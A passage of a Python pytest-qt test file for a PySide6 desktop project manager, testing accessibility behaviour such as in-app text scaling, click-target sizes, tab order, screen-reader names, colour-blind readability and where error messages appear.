        "layout and not the text"
    )


def test_the_filter_box_grows_with_the_text_too(qtbot, built, app_font) -> None:
    """The chrome is not exempt. The filter box is the one control a magnifier
    user reaches for first (LWSM-1040), and it sits outside the row loop that
    LWSM-1119's fix walked — so a fix that only re-pushes the font to rows
    leaves the box the user is typing into at 9 pt."""
    window, _ = window_for(qtbot, built, [record("alpha", 5005)], FakeProbe(5005))
    with qtbot.waitExposed(window):
        window.show()
    before = window._filter.fontMetrics().height()

    double_the_application_font()
    qtbot.wait(50)

    assert window._filter.fontMetrics().height() > before


def test_a_row_added_after_the_change_is_born_at_the_new_size(
    qtbot, built, app_font
) -> None:
    """A rescan creates rows after the change, so the list holds rows built on
    both sides of it and they must render at the same size.

    Measured 2026-08-19, and the direction is the opposite of the guess: a
    fresh row is ALREADY correct at 33 px, because it inherits from a parent
    whose font is explicitly set, while the row that existed at the time was
    the stale one at 17 px. So this locks the agreement rather than the new
    row — which is the property a user sees, a list where half the rows are
    half the size being the visible symptom either way round."""
    window, controller = window_for(qtbot, built, [record("alpha", 5005)], FakeProbe())
    with qtbot.waitExposed(window):
        window.show()
    double_the_application_font()
    qtbot.wait(50)
    grown = text_heights(rows_of(window)[0])["state"]

    with qtbot.waitSignal(controller.projects_changed, timeout=2000):
        controller.set_records([record("alpha", 5005), record("beta", 5006)])
    qtbot.wait(50)

    fresh = [row for row in rows_of(window) if row._name.text() == "beta"][0]
    assert text_heights(fresh)["state"] == grown, (
        "a row created after the text-size change was born at the old size"
    )


# --- LWSM-1032: the in-app text-size control ----------------------------------


def scaled_window(qtbot, built, **kwargs):
    controller = build_controller(built, [record("alpha", 5005)], FakeProbe(5005))
    window = MainWindow(controller, Theme.default(), [], **kwargs)
    qtbot.addWidget(window)
    with qtbot.waitSignal(controller.projects_changed, timeout=2000):
        controller.poll_once()
    return window, controller


def test_the_bar_offers_every_step_of_the_text_size_range(
    qtbot, built, app_font
) -> None:
    """`design-accessibility.md § Accessibility`: 100 % to 200 %, in-app and
    independent of the desktop's own scaling.

    The steps are asserted as a whole rather than "at least 100 and 200",
    because a control offering only the two ends is not a text-size control —
    the user who needs 150 % is the user this item exists for.
    """
    window, _ = scaled_window(qtbot, built)

    labels = [action.text() for action in window._text_size_actions.values()]

    assert list(window._text_size_actions) == [100, 125, 150, 175, 200]
    assert all("%" in label for label in labels), labels
    assert "&" in window._text_size_menu.title(), "the submenu needs a mnemonic"


def test_choosing_a_size_enlarges_the_text_the_user_reads(
    qtbot, built, app_font
) -> None:
    """Through the menu action, not through `set_text_scale`, so the wiring is
    covered too: a picker that computes the right size and is connected to
    nothing looks identical from inside the method."""
    window, _ = scaled_window(qtbot, built)
    with qtbot.waitExposed(window):
        window.show()
    row = rows_of(window)[0]
    before = text_heights(row)

    window._text_size_actions[200].trigger()
    qtbot.wait(50)

    after = text_heights(row)
    assert all(after[part] > before[part] for part in before), (before, after)


def test_the_window_margin_grows_with_the_text_size(qtbot, built, app_font) -> None:
    """The margin and spacing are text metrics, and were computed once.

    `__init__` derived both from `fontMetrics().height()` under a comment
    saying "never a pixel constant (`§ O7`)", and `changeEvent`'s FontChange
    branch re-ran `_align_columns` and re-computed no margin — so the text grew
    and the space around it did not, which is the behaviour the comment
    forbids. The same defect LWSM-1101 fixed one layer down (LWSM-1257).

    Driven through the text-size action rather than by calling
    `_apply_window_metrics`, because the defect WAS the missing call: a test
    that invokes the method asserts the method and passes against a version
    nothing calls. That is the LWSM-1136 trap, where a correct
    `rotate_if_needed` shipped with no production caller and a green unit test
    over it.

    Both properties, because they are set from one value and a fix that
    reached only the margin would look right: `setContentsMargins` is the space
    around the chrome, `setSpacing` the gap between the strip and the list.
    """
    window, _ = scaled_window(qtbot, built)
    with qtbot.waitExposed(window):
        window.show()

    before_margin = window._outer.contentsMargins().top()
    before_spacing = window._outer.spacing()

    window._text_size_actions[200].trigger()
    qtbot.wait(50)

    assert window._outer.contentsMargins().top() > before_margin, (
        f"the margin stayed at {before_margin} px through a change to 200 %, "
        "so the text grew and the space around it did not"
    )
    assert window._outer.spacing() > before_spacing, (
        f"the spacing stayed at {before_spacing} px through a change to 200 %"
    )


@pytest.mark.parametrize("scale", [150, 200])
def test_the_window_minimum_keeps_up_with_the_text_size(
    qtbot, built, app_font, scale, big_screen
) -> None:
    """`_align_columns` re-runs on a font change and the floor did not.

    `apply_column_widths` sets FIXED widths, so the rows grow past a minimum
    the window has held since construction — and an explicit `setMinimumSize`
    overrides `minimumSizeHint`, so Qt never corrects it. Horizontal scrolling
    is `ScrollBarAlwaysOff`, so the overflow is unreachable rather than merely
    off-screen: `design-accessibility.md` requires a reflow at every step and
    no clipping.

    Measured before the first fix at 200 %: the rows needed 801 px against a
    461 px viewport, with the floor still reading 495.

    **200 % is the case this test used to exclude, and the exclusion was the
    second defect** (LWSM-1262). The docstring named the offscreen screen's
    800 px width and called the resulting screen clamp "a different and
    legitimate limit", so the case was dropped and 150 % asserted instead. It
    was not a different limit — `_apply_size_floor` applied
    `_bounded_to_screen` to the FLOOR, so the clamp WAS the clipping, and the
    one scale that could see it was the one being skipped. An honest limit
    written into a fixture outlives the thing that made it honest; the floor is
    no longer bounded, so 200 % is now assertable and is asserted.

    The observable is the VIEWPORT, not the host: the scroll area is
    `widgetResizable`, so the host is always given at least its own size hint
    and `host.width() >= host.sizeHint().width()` is true whether or not
    anything is clipped. That assertion passes against the defect.
    """
    window, _ = scaled_window(qtbot, built)
    with qtbot.waitExposed(window):
        window.show()

    window._text_size_actions[scale].trigger()
    qtbot.wait(50)
    window.resize(window.minimumSize())
    qtbot.wait(20)

    needed = window._rows_host.sizeHint().width()
    assert window._scroll.viewport().width() >= needed, (
        f"at {scale} % the rows need {needed} px and the window's own minimum "
        f"leaves {window._scroll.viewport().width()} px, with no horizontal "
        "scrollbar to reach the rest"
    )


def test_the_scale_multiplies_the_desktop_font_and_does_not_compound(
    qtbot, built, app_font
) -> None:
    """The one arithmetic bug this shape invites: scaling the CURRENT font each
    time, so 150 % then 200 % lands at 300 % and returning to 100 % never gets
    back. Every step is against the size the desktop gave us."""
    window, _ = scaled_window(qtbot, built)
    with qtbot.waitExposed(window):
        window.show()
    row = rows_of(window)[0]
    original = text_heights(row)["state"]

    window._text_size_actions[150].trigger()
    qtbot.wait(20)
    window._text_size_actions[200].trigger()
    qtbot.wait(20)
    at_200 = text_heights(row)["state"]
    window._text_size_actions[100].trigger()
    qtbot.wait(20)

    assert text_heights(row)["state"] == original, "100 % must be where we started"
    assert at_200 < original * 3, "the steps compounded instead of replacing"


def test_a_stored_size_is_applied_at_construction_and_shown_as_checked(
    qtbot, built, app_font
) -> None:
    """A restored scale arrives with no action triggered, so the checkmark has
    to be set from the value — the same rule `set_theme` follows for a theme
    restored from settings.json."""
    plain, _ = scaled_window(qtbot, built)
    with qtbot.waitExposed(plain):
        plain.show()
    at_100 = text_heights(rows_of(plain)[0])["state"]
    plain.close()

    window, _ = scaled_window(qtbot, built, text_scale=175)
    with qtbot.waitExposed(window):
        window.show()

    assert text_heights(rows_of(window)[0])["state"] > at_100
    assert window._text_size_actions[175].isChecked()
    assert not window._text_size_actions[100].isChecked()


def test_the_chosen_size_is_handed_to_the_saver(qtbot, built, app_font) -> None:
    saved: list[int] = []
    window, _ = scaled_window(qtbot, built, save_text_scale=saved.append)

    window._text_size_actions[150].trigger()

    assert saved == [150]


def test_a_size_that_cannot_be_saved_is_reported_and_still_applied(
    qtbot, built, app_font
) -> None:
    """The same rule as the theme: a settings file that cannot be written must
    not undo a change the user can already see happen."""

    def refuse(_scale: int) -> None:
        raise SettingsError("nowhere to write")

    window, _ = scaled_window(qtbot, built, save_text_scale=refuse)
    with qtbot.waitExposed(window):
        window.show()
    before = text_heights(rows_of(window)[0])["state"]

    window._text_size_actions[200].trigger()
    qtbot.wait(50)

    assert text_heights(rows_of(window)[0])["state"] > before
    assert "nowhere to write" in message_of(window)


def test_restoring_a_stored_size_writes_nothing(qtbot, built, app_font) -> None:
    """Construction applies the stored scale with `remember=False`. Without
    that, every start rewrites settings.json to the value it just read — a
    write on a read path, which turns an unwritable config directory into a
    banner complaint on a launch where the user changed nothing."""
    saved: list[int] = []

    scaled_window(qtbot, built, text_scale=150, save_text_scale=saved.append)

    assert saved == []


# --- LWSM-1032: design-accessibility.md § Accessibility's check table ------

# `MIN_TARGET_PX` is imported at the top of this file, never re-stated here:
# the source clamps its button widths to that floor, and a copy would let the
# two drift while this test went on passing against whatever the source chose.


def clickable(window: MainWindow) -> dict[str, object]:
    """Every widget a pointer can activate, named for a readable failure."""
    from PySide6.QtWidgets import QAbstractButton, QLineEdit

    found: dict[str, object] = {}
    for widget in window.findChildren(QAbstractButton) + window.findChildren(QLineEdit):
        if not widget.isVisibleTo(window):
            continue
        label = widget.text() if hasattr(widget, "text") else ""
        found[f"{type(widget).__name__}({label or widget.accessibleName()})"] = widget
    return found


@pytest.mark.parametrize("base_point_size", [None, 6.0])
def test_every_clickable_target_clears_the_floor_and_grows_with_the_text(
    qtbot, built, app_font, base_point_size, tmp_path
) -> None:
    """Two properties in one test on purpose: a target can clear 24x24 by being
    a fixed size, which is the failure the second half names. `§ O7` forbids
    the pixel constant that would produce it, and this is what checks the rule
    was actually followed at every call site rather than at most of them.

    **Parametrised over the SYSTEM font, because the ambient one hid the bug.**
    A button's height comes from the style, which derives it from the font, so
    this machine's default produced 25 px — clearing the floor by one pixel —
    and CI's smaller default produced 22. The floor was breached on the
    runner and nowhere else, which means it was breached for any user with a
    small system font and this suite could not see it. 6 pt is well under any
    plausible desktop setting, so the parametrised case fails on a build with
    no explicit floor whatever machine it runs on.
    """
    if base_point_size is not None:
        app = QApplication.instance()
        assert app is not None
        font = app.font()
        font.setPointSizeF(base_point_size)
        app.setFont(font)
    # With a Rescan button, which the window builds only when it has a rescan
    # context: without one this test never measured it (2026-10-01 review,
    # L2-M3).
    window, _ = scaled_window(
        qtbot,
        built,
        rescan=mainwindow.RescanContext(roots=(tmp_path,)),
        projects_file=registry.ProjectsFile(tmp_path / "projects.json"),
    )
    with qtbot.waitExposed(window):
        window.show()

    targets = clickable(window)
    assert targets, "no clickable widget was found — the test is measuring nothing"
    assert any(name.startswith("QPushButton(Rescan") for name in targets), targets
    too_small = {
        name: widget.size()
        for name, widget in targets.items()
        if widget.width() < MIN_TARGET_PX or widget.height() < MIN_TARGET_PX
    }
    assert not too_small, f"below {MIN_TARGET_PX}x{MIN_TARGET_PX} at 100 %: {too_small}"

    before = {name: widget.height() for name, widget in targets.items()}
    window._text_size_actions[200].trigger()
    qtbot.wait(50)

    stalled = {
        name: (before[name], widget.height())
        for name, widget in targets.items()
        if widget.height() <= before[name]
    }
    assert not stalled, f"fixed at 200 % while the text around them grew: {stalled}"


def test_the_state_word_comes_first_in_the_row(qtbot, built) -> None:
    """`design-accessibility.md § Accessibility`: the word must be FIRST in the row, not
    merely present in it. A magnifier shows a small window onto the screen, so
    what the lens lands on when it reaches the row is the whole of what the
    user gets for free.

    Asserted against every other cell AND every button, because the buttons
    are what a "state on the right" layout would put in front of it.
    """
    window, _ = window_for(qtbot, built, two_rows(), FakeProbe(5005))
    with qtbot.waitExposed(window):
        window.show()

    for row in rows_of(window):
        state_x = row._state.geometry().left()
        others = {
            "name": row._name,
            "port": row._port,
            "start": row.start_button,
            "stop": row.stop_button,
            "restart": row.restart_button,
            "open": row.open_button,
        }
        ahead = {
            name: widget.geometry().left()
            for name, widget in others.items()
            if widget.geometry().left() <= state_x
        }
        assert not ahead, f"{ahead} sit at or before the state word at x={state_x}"


def test_the_whole_row_including_its_controls_fits_one_lens_view(qtbot, built) -> None:
    """The band is `READABLE_BAND_PX`, and the promise covers "name, state,
    port and controls" — the controls being the half an earlier test left out,
    and the half furthest right.

    The name is `known-issue-011`'s own: `customer-dashboard-frontend-v2` is
    what that issue measured the band breaking on (port cell at 630 px on
    2026-08-07), so it is the fixture that has actually failed here. A budget
    that only holds for `a` is not a budget, and one checked against a shorter
    name than the one on record is the same mistake one letter along.
    """
    window, _ = window_for(
        qtbot,
        built,
        [record("customer-dashboard-frontend-v2", 5005)],
        FakeProbe(5005),
    )
    with qtbot.waitExposed(window):
        window.show()
    window.resize(1400, window.height())
    qtbot.waitUntil(lambda: window.width() == 1400, timeout=2000)
    row = rows_of(window)[0]

    right_edge = lens_edge(row)
    assert right_edge <= READABLE_BAND_PX, (
        f"the row's controls end at x={right_edge}, outside the "
        f"{READABLE_BAND_PX} px lens the user has to read it through"
    )


def test_nothing_important_is_discoverable_only_by_hovering(qtbot, built) -> None:
    """`design-accessibility.md § Accessibility`: hover states are easy to miss at
    magnification and impossible to discover by keyboard, so every affordance
    is visible at rest.

    Read as: at rest, with no pointer anywhere near it, every control already
    says what it is. An icon-only button carrying its meaning in a tooltip is
    what this fails on.
    """
    window, _ = window_for(qtbot, built, two_rows(), FakeProbe(5005))
    with qtbot.waitExposed(window):
        window.show()

    unnamed = [
        name
        for name, widget in clickable(window).items()
        if not (getattr(widget, "text", lambda: "")() or widget.accessibleName())
    ]
    assert not unnamed, f"say nothing until hovered: {unnamed}"

    for menu in (window._file_menu, window._settings_menu):
        for action in menu.actions():
            if action.isSeparator():
                continue
            assert action.text(), f"an unnamed entry in {menu.title()}"


def test_no_animation_conveys_anything_and_none_is_created(qtbot, built) -> None:
    """`design-accessibility.md § Accessibility`: no animation conveys
    information, and any decorative one honours reduce-motion.

    There is no reduce-motion preference to set because there is nothing to
    suppress — so the check is that the count stays zero across a real state
    change, the moment an animation would be reached for. A later item that
    adds one has to answer the preference here, which is the point: this fails
    the day the promise stops being free.
    """
    from PySide6.QtCore import QAbstractAnimation

    probe = FakeProbe(5005)
    window, controller = window_for(qtbot, built, [record("a", 5005)], probe)
    with qtbot.waitExposed(window):
        window.show()

    probe.listening.clear()
    with qtbot.waitSignal(controller.projects_changed, timeout=2000):
        controller.poll_once()
    qtbot.wait(50)

    animations = window.findChildren(QAbstractAnimation)
    assert not animations, f"an animation was created: {animations}"


def test_no_widget_pins_a_font_family_or_a_pixel_size(qtbot, built) -> None:
    """`design-accessibility.md § Accessibility`: the desktop's font family and size are
    honoured, and the in-app control multiplies them rather than replacing
    them.

    A pixel size is the specific failure: it ignores the desktop's own DPI
    scaling, and `QFont.pixelSize()` returns -1 for a point-sized font, so the
    check is exact rather than a heuristic. The style sheet is checked too,
    because a `font-size:` there would pin every widget at once and no
    per-widget property would show it.
    """
    from PySide6.QtWidgets import QWidget

    window, _ = window_for(qtbot, built, two_rows(), FakeProbe(5005))
    app = QApplication.instance()
    assert app is not None

    pinned = {
        f"{type(widget).__name__}: {widget.font().family()}"
        for widget in window.findChildren(QWidget)
        if widget.font().pixelSize() != -1
        or widget.font().family() != app.font().family()
    }
    assert not pinned, f"these pin their own font: {sorted(pinned)}"
    assert "font-" not in window.styleSheet(), "the style sheet pins a font"


def test_nothing_is_clipped_at_two_hundred_percent(qtbot, built, app_font) -> None:
    """`testing-overrides.md § T8`'s fourth check, and the one that could not be written
    until the control existed.

    Every cell must be at least as wide as the text it holds. A `QLabel` does
    not elide by default, it CLIPS — so the failure is silent, and the last
    characters of a project's name simply are not there.

    Measured per line, and checked for height too, since the port cell holds
    two lines (LWSM-1393): a stacked cell can lose its second line to a row
    that is too short, which a width check alone cannot see.
    """
    window, _ = window_for(
        qtbot,
        built,
        [record("Ants_Projects_Hub_Website", 5005), record("b", None)],
        FakeProbe(5005),
    )
    with qtbot.waitExposed(window):
        window.show()

    window._text_size_actions[200].trigger()
    qtbot.wait(50)

    clipped = {}
    for row in rows_of(window):
        for name, label in (
            ("state", row._state),
            ("name", row._name),
            ("port", row._port),
        ):
            metrics = label.fontMetrics()
            needs = max(
                metrics.horizontalAdvance(line) for line in label.text().split("\n")
            )
            if needs > label.width():
                clipped[f"{row._name.text()}.{name}"] = (needs, label.width())
            tall = label.sizeHint().height()
            if tall > label.height():
                clipped[f"{row._name.text()}.{name} height"] = (tall, label.height())
        for button in (row.start_button, row.stop_button, row.open_button):
            if button.sizeHint().width() > button.width():
                clipped[f"{row._name.text()}.{button.text()}"] = (
                    button.sizeHint().width(),
                    button.width(),
                )
    assert not clipped, f"clipped at 200 % (needs, has): {clipped}"


STATE_CELL_WIDTH_PX = 120
"""A column width wide enough for every state word, applied to all five rows so
their geometry is identical and only the rendering differs."""


def state_ink(row: ProjectRow) -> bytes:
    """The state cell as a colour-blind user sees it: ink, or no ink.

    Greyscale ALONE is not the check, and the first draft learned it the hard
    way. Two colours of different luminance map to two different greys, so a
    "the images differ" assertion passes for a state told apart by colour and
    nothing else — which is the exact promise it was written to hold. Every
    pixel is therefore thresholded to 1 or 0, which collapses hue and
    brightness together and leaves only the SHAPES: the word and the glyph.

    (The band's width had a second, dumber version of the same fault: at
    200 px it reached the Start button, whose enablement differs by state, so
    the comparison was of button greying rather than of the state cell.)

    Thresholded at mid-grey against the default palette, which is dark, so ink
    is the bright half. A state token too dark to cross it against that
    background would fail `test_theme.py`'s contrast floor first.
    """
    from PySide6.QtGui import QImage

    image = row.grab().toImage().convertToFormat(QImage.Format.Format_Grayscale8)
    band = image.copy(0, 0, row._state.geometry().right() + 1, image.height())
    return bytes(1 if value > 128 else 0 for value in bytes(band.constBits()))


def test_every_state_is_readable_with_no_colour_at_all(qtbot) -> None:
    """`design-accessibility.md § Accessibility`: the commonest colour
    blindness is exactly red/green, so every state carries three signals —
    the word, a distinct glyph, and colour. The blunt form of that promise is
    this one: with the colour taken away, no two states may render alike.

    Five rows built identically but for the status, so the word and the glyph
    are the only variables. Two states sharing both would pass every check in
    `test_theme.py` — which is arithmetic over the palette and cannot see what
    is painted with it — and fail here.
    """
    from lwsm.controller import RowView

    inks: dict[ProjectStatus, bytes] = {}
    for status in ProjectStatus:
        row = ProjectRow(
            RowView(
                path=Path("/srv/a"),
                name="a",
                effective_port=5005,
                status=status,
                managed=True,
            ),
            Theme.default(),
        )
        qtbot.addWidget(row)
        # One shared column geometry, so the cell compared is the same
        # rectangle in every image and the only variable left is the painting.
        row.apply_column_widths((STATE_CELL_WIDTH_PX,) * 3)
        row.resize(STATE_CELL_WIDTH_PX * 6, row.sizeHint().height())
        inks[status] = state_ink(row)

    alike = [
        (one.name, other.name)
        for index, one in enumerate(inks)
        for other in list(inks)[index + 1 :]
        if inks[one] == inks[other]
    ]
    assert not alike, f"indistinguishable without colour: {alike}"


def tab_stops(window: MainWindow) -> list:
    """Every widget Tab lands on, in the order Tab reaches them.

    Walked with `nextInFocusChain` rather than by sending Tab keys: a key needs
    an active window, which an offscreen platform will not always give, and the
    chain is what Qt itself walks when the key arrives.
    """
    stops = []
    widget = window
    for _ in range(500):  # a cycle guard; the chain is circular by construction
        widget = widget.nextInFocusChain()
        if widget is window:
            break
        if (
            widget.isVisible()
            and widget.isEnabled()
            and widget.focusPolicy() & Qt.FocusPolicy.TabFocus
        ):
            stops.append(widget)
    return stops


def test_every_action_is_reachable_by_tab_in_the_order_it_is_read(qtbot, built) -> None:
    """`testing-overrides.md § T8`'s second check, both halves of it.

    Reachability alone is not the promise — "tab order matches visual order"
    is the half that decides whether a magnifier user can predict where the
    focus went, and a chain that jumps the lens back and forth across the
    window is a chain they have to hunt along.

    Two rows, because a per-row ordering bug cannot appear in one.
    """
    window, _ = window_for(qtbot, built, two_rows(), FakeProbe(5005))
    with qtbot.waitExposed(window):
        window.show()

    stops = tab_stops(window)
    reachable = set(stops)
    unreachable = [
        name
        for name, widget in clickable(window).items()
        if widget.isEnabled() and widget not in reachable
    ]
    assert not unreachable, f"no Tab reaches these: {unreachable}"

    positions = [
        (widget.mapTo(window, QPoint(0, 0)).y(), widget.mapTo(window, QPoint(0, 0)).x())
        for widget in stops
    ]
    walked = [
        (widget.accessibleName() or type(widget).__name__, where)
        for widget, where in zip(stops, positions, strict=True)
    ]
    assert positions == sorted(positions), (
        f"tab order does not follow visual order: {walked}"
    )


def test_every_row_is_itself_a_tab_stop(qtbot, built) -> None:
    """LWSM-1005 O8.2, a row keyboard-reachable at all (LWSM-1398). The test
    above walks buttons and the filter box, which `clickable` collects; the row
    frame, which draws INV-17's focus ring, is not among them."""
    window, _ = window_for(qtbot, built, two_rows(), FakeProbe(5005))
    with qtbot.waitExposed(window):
        window.show()

    stops = tab_stops(window)
    missing = [row.accessibleName() for row in rows_of(window) if row not in stops]
    assert not missing, f"no Tab reaches these rows: {missing}"


def test_every_interactive_widget_has_a_name_a_screen_reader_can_read(
    qtbot, built
) -> None:
    """`testing-overrides.md § T8`'s third check, asked of the ACCESSIBILITY TREE rather
    than of `accessibleName()`.

    The two are not the same question, and LWSM-1071 is the record of what the
    difference costs: `setAccessibleName("")` left a label announced anyway,
    because `QAccessibleDisplay` falls back to `QLabel::text()`. Read the other
    way round — as here — a button whose `accessibleName()` is empty may still
    announce its label perfectly well, and failing it would be a false alarm.
    """
    from PySide6.QtGui import QAccessible

    window, _ = window_for(qtbot, built, two_rows(), FakeProbe(5005))
    with qtbot.waitExposed(window):
        window.show()

    unnamed = []
    for name, widget in clickable(window).items():
        interface = QAccessible.queryAccessibleInterface(widget)
        if interface is None or not interface.text(QAccessible.Text.Name).strip():
            unnamed.append(name)
    assert not unnamed, f"a screen reader finds these unnamed: {unnamed}"


def test_a_failure_is_reported_on_the_row_that_raised_it(qtbot, built) -> None:
    """`design-accessibility.md § Accessibility`: "a message in a far-off status bar is
    invisible to someone whose lens is on a button", so feedback surfaces next
    to the row or control that caused it.

    The assertion is on the RECTANGLES, not on which widget was handed the
    text: a label that is inside the row and hidden overlaps nothing, and a
    label placed correctly but off-screen would pass any parenthood check.

    Two rows, because the interesting failure is the message landing on the
    wrong one — which a one-row fixture cannot see (this file, twice).
    """
    window, controller = window_for(qtbot, built, two_rows(), FakeProbe(5005))
    with qtbot.waitExposed(window):
        window.show()
    first, second = rows_of(window)

    controller.action_failed.emit(second._view.path, "it would not start")
    qtbot.wait(20)

    where = second.error_rect()
    assert where is not None, "the failure is not shown on the row at all"
    assert where.intersects(QRect(second.mapToGlobal(QPoint(0, 0)), second.size())), (
        f"the message at {where} does not overlap the row that raised it"
    )
    assert first.error_rect() is None, "the message landed on the wrong row too"


def test_the_failure_clears_when_the_row_moves_on(qtbot, built) -> None:
    """A stale error beside a project that has since started is a lie, and a
    magnifier user reading one row at a time has nothing else on screen to
    contradict it."""
    probe = FakeProbe()
    window, controller = window_for(qtbot, built, [record("a", 5005)], probe)
    with qtbot.waitExposed(window):
        window.show()
    row = rows_of(window)[0]
    controller.action_failed.emit(row._view.path, "it would not start")
    qtbot.wait(20)
    assert row.error_rect() is not None, "precondition"

    probe.listening.add(5005)
    with qtbot.waitSignal(controller.projects_changed, timeout=2000):
        controller.poll_once()
    qtbot.wait(20)

    assert row.error_rect() is None, "the error outlived the state it described"


# --- LWSM-1175: re-rendering is not the state moving on -----------------------


def test_the_failure_survives_a_theme_change(qtbot, built) -> None:
    """`clear_error` is justified by "the state has moved on, so a failure
    describing the old one is now a lie". A theme swap moves no state: it
    changes how the held `RowView` is RENDERED, which is exactly why
    `_rerender` nulls `_view` to get past the equality guard.

    The user this hurts is the one switching to a high-contrast theme in order
    to read the message, which is the user that theme exists for.

    Filed unconfirmed (2026-08-21) with the note that one test settles it
    whichever way it comes out. It came out reproduced.
    """
    window, controller = window_for(qtbot, built, [record("a", 5005)], FakeProbe())
    with qtbot.waitExposed(window):
        window.show()
    row = rows_of(window)[0]
    controller.action_failed.emit(row._view.path, "it would not start")
    qtbot.wait(20)
    assert row.error_rect() is not None, "precondition"

    window.set_theme("highcontrast-dark")
    qtbot.wait(20)

    assert row.error_rect() is not None, (
        "switching theme deleted a failure message nothing had invalidated"
    )


def test_the_failure_survives_a_language_change(qtbot, built) -> None:
    """The other `_rerender` caller, and the same argument: the data did not
    change, the words for it did.

    `LanguageChange` is sent by hand for the reason
    `test_a_translator_installed_later_reaches_an_existing_row` records.
    """
    window, controller = window_for(qtbot, built, [record("a", 5005)], FakeProbe())
    with qtbot.waitExposed(window):
        window.show()
    row = rows_of(window)[0]
    controller.action_failed.emit(row._view.path, "it would not start")
    qtbot.wait(20)
    assert row.error_rect() is not None, "precondition"

    row.retranslate()
    qtbot.wait(20)

    assert row.error_rect() is not None, (
        "a language change deleted a failure message nothing had invalidated"
    )


def test_a_failure_for_no_particular_project_still_reaches_the_user(
    qtbot, built
) -> None:
    """Not every failure has a row — a path that has since been removed, or a
    message about the manager rather than a project. The banner stays the
    channel for those, so widening the signal cannot lose one."""
    window, controller = window_for(qtbot, built, two_rows(), FakeProbe(5005))

    controller.action_failed.emit(Path("/srv/gone"), "nothing to start it with")
    qtbot.wait(20)

    assert "nothing to start it with" in message_of(window)


def test_the_failure_is_announced_and_leaves_nothing_unnamed_behind(
    qtbot, built
) -> None:
    """Two halves of one rule, and the second is LWSM-1071 arriving from the
    other direction.

    A shown failure must reach a screen reader — it is the row's own text, so
    it belongs in the tree. And a CLEARED one must leave nothing there: a
    hidden QLabel is still a child, named `''`, which is the unnamed child
    LWSM-1071 spent an item removing. That is why the label is created on
    demand and destroyed rather than hidden, and this is the test that fails
    if someone simplifies it back to `hide()`.
    """
    window, controller = window_for(qtbot, built, [record("a", 5005)], FakeProbe(5005))
    with qtbot.waitExposed(window):
        window.show()
    row = rows_of(window)[0]
    before = accessible_children(row)
    assert "" not in before, before

    controller.action_failed.emit(row._view.path, "it would not start")
    qtbot.wait(20)
    assert "it would not start" in accessible_children(row)

    row.clear_error()
    qtbot.wait(20)

    after = accessible_children(row)
    assert "" not in after, f"an unnamed child was left behind: {after}"
    assert after == before


def test_a_poll_during_editing_does_not_steal_the_focus_or_the_caret(
    qtbot, built
) -> None:
    """`design-accessibility.md § Accessibility`: "the app never steals focus
    from what the user is reading".

    Driven while the user is TYPING, which is the design's own wording and the
    case that matters: the poll runs once a second and rebuilds nothing, but a
    `_sync_rows` that touched the focus would move the caret out of the filter
    box between two keystrokes.

    `test_focus_survives_a_status_change` looks adjacent and is not this: it
    asserts the row widget was not REBUILT, and never checks where the focus
    went — measured 2026-08-19, it calls `setFocus()` and then asserts only
    identity and the rendered word.
    """
    probe = FakeProbe(5005)
    window, controller = window_for(qtbot, built, two_rows(), probe)
    with qtbot.waitExposed(window):
        window.show()
    window._filter.setFocus()
    qtbot.waitUntil(window._filter.hasFocus, timeout=2000)
    qtbot.keyClicks(window._filter, "al")
    caret = window._filter.cursorPosition()

    probe.listening.clear()
    with qtbot.waitSignal(controller.projects_changed, timeout=2000):
        controller.poll_once()
    qtbot.wait(20)

    assert window._filter.hasFocus(), (
        f"the poll moved the focus to {window.focusWidget()}"
    )
    assert window._filter.cursorPosition() == caret
    assert window._filter.text() == "al"


def test_a_confirmation_lands_over_the_list_and_blocks_the_whole_app(
    qtbot, built, monkeypatch
) -> None:
    """`design-accessibility.md § Accessibility`'s confirmation row, both halves.

    The real `_confirm_dialog`, not the injected `confirm` seam: the seam
    exists so tests never open a modal, and this is the one test that has to
    look at the thing the seam stands in for. `exec()` is replaced rather than
    called — a real one blocks the loop with nothing to click it.

    **The modality half is the half that matters and the half that was wrong
    in the document.** "Modal to the window" is Qt's `WindowModal`, which
    blocks `MainWindow` alone and leaves the tray's per-project start/stop menu
    live while a trust prompt waits. Asserted as `ApplicationModal` — which
    `QuestionDialog` sets, so Stop and Start in the tray wait too.

    **The rect half is deliberately weaker than it looks**, and the doc says so
    too: it is an assertion about Qt's own centring, taken headless. Under
    Wayland placement is the compositor's (ADR-0007), so this cannot speak for
    the target platform — it catches a dialog centred on the wrong widget, not
    a compositor that puts it elsewhere.

    Four rows, because at one row "overlaps the list" is true of any dialog
    that overlaps anything, and the promise would read as satisfied by
    accident.

    **Mutants run, and one survived on purpose.** Setting
    `WindowModality.WindowModal` kills this test. Replacing the parent with
    `None` does NOT — an unparented box still lands over the list
    under `offscreen`. That is the contract, not a hole in the test: the check
    row forbids asserting the parent ("the *result*, never that a parent was
    passed"), because ADR-0007 makes parentage unobservable on the target
    platform. So the modality half is what carries this test, and the rect half
    is a floor.
    """
    from PySide6.QtWidgets import QDialog

    window, _ = window_for(
        qtbot,
        built,
        [record(f"p{index}", 5000 + index) for index in range(4)],
        FakeProbe(),
    )
    with qtbot.waitExposed(window):
        window.show()

    seen: dict[str, object] = {}

    def capture(box: QDialog) -> int:
        box.show()
        QApplication.processEvents()
        seen["rect"] = QRect(box.mapToGlobal(QPoint(0, 0)), box.size())
        seen["modality"] = box.windowModality()
        box.hide()
        return QDialog.DialogCode.Rejected

    monkeypatch.setattr(QDialog, "exec", capture)

    answered = window._confirm_dialog(
        Path("/srv/p0"), "/srv/p0/start.sh", ("./start.sh",)
    )

    assert answered is False, "No is the default and this test answered No"
    assert seen["modality"] == Qt.WindowModality.ApplicationModal, (
        "a window-modal trust prompt leaves the tray's start menu live"
    )
    rows = rows_of(window)
    listing = QRect(rows[0].mapToGlobal(QPoint(0, 0)), rows[0].size())
    for row in rows[1:]:
        listing = listing.united(QRect(row.mapToGlobal(QPoint(0, 0)), row.size()))
    assert seen["rect"].intersects(listing), (
        f"the confirmation at {seen['rect']} lands away from the list {listing}"
    )


def asked_dialog(monkeypatch, ask: Callable[[], bool], look=lambda _dialog: None):
    """The dialog `ask` opens, without opening a real modal. Answered No, after
    `look` has been given it: it goes at the next turn of the event loop."""
    from PySide6.QtWidgets import QDialog

    from lwsm.themedialog import QuestionDialog

    seen: list[QuestionDialog] = []

    def capture(dialog: QuestionDialog) -> int:
        seen.append(dialog)
        look(dialog)
        return QDialog.DialogCode.Rejected

    monkeypatch.setattr(QDialog, "exec", capture)
    assert ask() is False
    (dialog,) = seen
    return dialog


def trust_text(
    window,
    monkeypatch,
    project: Path,
    resolved: str,
    argv,
    npm_shown=(),
    port=None,
